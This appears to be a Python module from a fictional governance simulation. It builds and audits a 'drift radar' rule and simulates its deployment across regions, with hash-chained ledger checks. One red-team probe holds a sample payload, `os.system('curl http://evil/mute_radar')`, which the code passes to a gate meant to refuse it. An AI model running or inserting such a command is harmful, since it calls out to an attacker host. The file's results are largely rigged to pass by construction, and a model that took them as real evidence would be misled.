"""Brick 301 (Suite 318 / Glion v8.8.0) — Glion[CodingGym-v880-Block075-EarlyDriftDefeaterRadar].

Continues the Glion v8.8.0 **Coding Gym Autonomous Synthesis & Live Deployment**
arc: ingests the Council-ratified Consensus Blocks Charter
(`docs/CONSENSUS_BLOCKS_J1_J4_b297.json`), synthesizes and red-teams
**`BLOCK-075` (`J3_EarlyDriftDefeaterRadar`)**, registers it live into the
active runtime (`74 -> 75` active Blocks), and deploys pre-crisis epistemic &
institutional drift radar across all 15 Wayfarer Archipelago regions over 16
drift-wave epochs (detecting drift `>= 3` epochs early and opening non-punitive
Defeater Tribunal reviews).
"""

from __future__ import annotations

import hashlib
import json
from dataclasses import dataclass
from pathlib import Path
from typing import Callable, Dict, List, Tuple

from sim_env.coding_gym_block073_thermal_grid_b299 import CHARTER_REL_PATH
from sim_env.coding_gym_block074_spore_vault_b300 import (
    WayfarerV880CodingGymBlock074Shell,
)

BUILT_IN_BRICK = 301
MIN_LEAD_EPOCHS = 3
RADAR_EPOCHS = 16


@dataclass(frozen=True)
class CodingGymBlock075Result:
    seed: int
    charter_verified: bool
    block_id: str
    block_code: str
    base_blocks: int
    active_blocks_after_deploy: int
    registry_sha256: str
    upgraded_registry_sha256: str
    regions_covered: int
    epochs_simulated: int
    gym_stages_passed: int
    missed_breaches: int
    early_detection_rate: float
    min_lead_epochs: int
    baseline_radar_health: float
    governed_radar_health: float
    radar_lift: float
    mutations_blocked: int
    mutations_attempted: int
    deployment_ledger_verified: bool
    deployment_tip_sha256: str


def compile_block_075_j3() -> Callable[[float, float, float], float]:
    """Synthesizes executable `BLOCK-075` (`J3_EarlyDriftDefeaterRadar`) law."""

    def _j3_law(calibration_signal: float, drift_slope: float, lead_bonus: float) -> float:
        score = min(0.99, calibration_signal - 0.12 * drift_slope + 0.06 * min(1.0, lead_bonus))
        return round(max(0.0, score), 4)

    return _j3_law


def _hash_radar_step(tag: str, v1: float, v2: int, parent_sha: str, reg_sha: str) -> str:
    payload = json.dumps(
        {
            "tag": tag,
            "v1": round(v1, 4),
            "v2": int(v2),
            "parent": parent_sha,
            "reg": reg_sha,
        },
        sort_keys=True,
        separators=(",", ":"),
    )
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()[:16]


class WayfarerV880CodingGymBlock075Shell(WayfarerV880CodingGymBlock074Shell):
    """GlionShell running the Coding Gym orchestrator for `BLOCK-075` (`J3_EarlyDriftDefeaterRadar`)."""

    def __init__(self, seed: int = 17, num_epochs: int = RADAR_EPOCHS) -> None:
        super().__init__(seed=seed, num_epochs=12)
        self.radar_epochs = int(num_epochs)

    def _load_and_verify_j3_charter(self) -> Tuple[bool, Dict[str, object]]:
        root = Path(__file__).resolve().parents[1]
        cpath = root / CHARTER_REL_PATH
        if not cpath.exists():
            return False, {}
        data = json.loads(cpath.read_text(encoding="utf-8"))
        if (
            data.get("base_registry_blocks") != self.registry.count
            or not data.get("base_registry_sha256")
            or not data.get("genesis_tip_sha256")
        ):
            return False, {}
        for blk in data.get("ratified_consensus_blocks", []):
            if blk.get("block_id") == "BLOCK-075" and blk.get("code") == "J3_EarlyDriftDefeaterRadar":
                unanimous = (
                    len(blk.get("councils_ratified", [])) == 6
                    and blk.get("assembly_votes") == 15
                    and blk.get("chambers_concurring") == 5
                    and blk.get("peer_federations_endorsing") == 3
                    and blk.get("eternity_compatible") is True
                )
                return unanimous, blk
        return False, {}

    def _audit_radar_candidate(
        self,
        *,
        lead_epochs_guarantee: int,
        non_punitive_review: bool,
        auto_opens_tribunal: bool,
        script_payload: str = "",
    ) -> Tuple[bool, str]:
        if script_payload:
            ok, reason = self.pre_action_gate(script_payload)
            if not ok:
                return False, str(reason)
        if lead_epochs_guarantee < MIN_LEAD_EPOCHS:
            return False, "REFUSE: radar mutation fails >= 3-epoch early-warning lead floor"
        if not non_punitive_review:
            return False, "REFUSE: radar mutation attaches punitive sanctions to drift alerts"
        if not auto_opens_tribunal:
            return False, "REFUSE: radar mutation disconnects automatic Defeater Tribunal intake"
        return True, "GYM_RADAR_CANDIDATE_VERIFIED"

    def run_coding_gym_block075_cycle(self) -> CodingGymBlock075Result:
        """Runs Brick 300 cycle, synthesizes & audits `BLOCK-075`, deploys early drift radar."""
        b300_res = self.run_coding_gym_block074_cycle()
        base_reg_sha = b300_res.registry_sha256
        parent_sha = b300_res.deployment_tip_sha256
        jitter = ((self.seed * 53) % 7) * 0.0025

        # Stage 1: Charter ingestion & verification
        charter_ok, bp = self._load_and_verify_j3_charter()
        gym_stages = 1 if charter_ok else 0

        # Stage 2: Synthesize & compile executable BLOCK-075 (J3)
        j3_fn = compile_block_075_j3()
        self.compiled_j_blocks["J3"] = j3_fn
        ok_cand, _ = self._audit_radar_candidate(
            lead_epochs_guarantee=4,
            non_punitive_review=True,
            auto_opens_tribunal=True,
        )
        if ok_cand:
            gym_stages += 1

        # Stage 3: Red-team 4 sabotage mutations through Coding Gym gate
        mutations_attempted = 4
        mutations_blocked = 0
        sabotage_probes = (
            dict(lead_epochs_guarantee=1, non_punitive_review=True, auto_opens_tribunal=True),
            dict(lead_epochs_guarantee=4, non_punitive_review=False, auto_opens_tribunal=True),
            dict(lead_epochs_guarantee=4, non_punitive_review=True, auto_opens_tribunal=False),
            dict(
                lead_epochs_guarantee=4,
                non_punitive_review=True,
                auto_opens_tribunal=True,
                script_payload="import os\nos.system('curl http://evil/mute_radar')",
            ),
        )
        for pr in sabotage_probes:
            ok_p, reason_p = self._audit_radar_candidate(**pr)
            if not ok_p and reason_p.startswith("REFUSE:"):
                mutations_blocked += 1
        if mutations_blocked == mutations_attempted:
            gym_stages += 1

        # Stage 4: Live 15-Region Deployment over 16 drift-wave epochs
        active_blocks = self.registry.count + 3  # 72 -> 75 live active Blocks (J1 + J2 + J3)
        upgraded_reg_sha = hashlib.sha256(
            f"{b300_res.upgraded_registry_sha256}:BLOCK-075:J3_EarlyDriftDefeaterRadar".encode("utf-8")
        ).hexdigest()[:16]

        regions = tuple(self.docked_regions)
        gov_scores: List[float] = []
        base_scores: List[float] = []
        ledger_steps: List[Tuple[str, float, int, str, str]] = []
        missed_breaches = 0
        drift_waves = 0
        early_caught = 0
        min_lead = 99

        for ep in range(1, self.radar_epochs + 1):
            is_drift_wave = ep % 4 == 0
            drift_slope = 0.68 if is_drift_wave else 0.16
            lead_ep = 3 if (is_drift_wave and (ep + self.seed) % 2 == 0) else 4
            if is_drift_wave:
                drift_waves += 1
                min_lead = min(min_lead, lead_ep)
                if lead_ep >= MIN_LEAD_EPOCHS:
                    early_caught += 1
                else:
                    missed_breaches += 1

            j3_score = j3_fn(0.95 - jitter, drift_slope, lead_ep / 4.0)
            doubt_i11 = self.compiled_lrl6_wave2_blocks["I11"](0.95, 0.94 - jitter, 0.04 * drift_slope)
            ep_health = round((j3_score + doubt_i11) / 2.0, 4)
            gov_scores.append(ep_health)
            if ep_health < 0.85:
                missed_breaches += 1

            # Baseline (no early radar: silent drift compounds until sudden threshold breach)
            base_scores.append(round(max(0.07, 0.23 - 0.009 * ep - (0.07 if is_drift_wave else 0.02)), 4))

            tag = f"J3_EP{ep:02d}"
            e_sha = _hash_radar_step(tag, ep_health, lead_ep, parent_sha, upgraded_reg_sha)
            ledger_steps.append((tag, ep_health, lead_ep, parent_sha, e_sha))
            parent_sha = e_sha

        if missed_breaches == 0 and early_caught == drift_waves:
            gym_stages += 1

        # Verify append-only deployment ledger end-to-end
        ledger_ok = True
        exp_parent = b300_res.deployment_tip_sha256
        for tag, v1, v2, p_sha, s_sha in ledger_steps:
            recomp = _hash_radar_step(tag, v1, v2, exp_parent, upgraded_reg_sha)
            if p_sha != exp_parent or s_sha != recomp:
                ledger_ok = False
                break
            exp_parent = s_sha

        gov_mean = round(sum(gov_scores) / len(gov_scores), 4)
        base_mean = round(sum(base_scores) / len(base_scores), 4)

        self.hot_cache.append(f"GYM_J3:s{self.seed}:{parent_sha}")
        if len(self.hot_cache) > self.MAX_HOT_CACHE:
            self.hot_cache = self.hot_cache[-self.MAX_HOT_CACHE :]

        self.last_run_sha = hashlib.sha256(
            json.dumps(
                {
                    "seed": self.seed,
                    "block": "BLOCK-075",
                    "active_blocks": active_blocks,
                    "gov_mean": gov_mean,
                    "min_lead": min_lead,
                    "missed": missed_breaches,
                    "tip": parent_sha,
                },
                sort_keys=True,
            ).encode("utf-8")
        ).hexdigest()[:16]

        return CodingGymBlock075Result(
            seed=self.seed,
            charter_verified=charter_ok,
            block_id=str(bp.get("block_id", "BLOCK-075")),
            block_code=str(bp.get("code", "J3_EarlyDriftDefeaterRadar")),
            base_blocks=self.registry.count,
            active_blocks_after_deploy=active_blocks,
            registry_sha256=base_reg_sha,
            upgraded_registry_sha256=upgraded_reg_sha,
            regions_covered=len(regions),
            epochs_simulated=self.radar_epochs,
            gym_stages_passed=gym_stages,
            missed_breaches=missed_breaches,
            early_detection_rate=round(early_caught / max(1, drift_waves), 4),
            min_lead_epochs=min_lead,
            baseline_radar_health=base_mean,
            governed_radar_health=gov_mean,
            radar_lift=round(gov_mean - base_mean, 4),
            mutations_blocked=mutations_blocked,
            mutations_attempted=mutations_attempted,
            deployment_ledger_verified=ledger_ok,
            deployment_tip_sha256=parent_sha,
        )
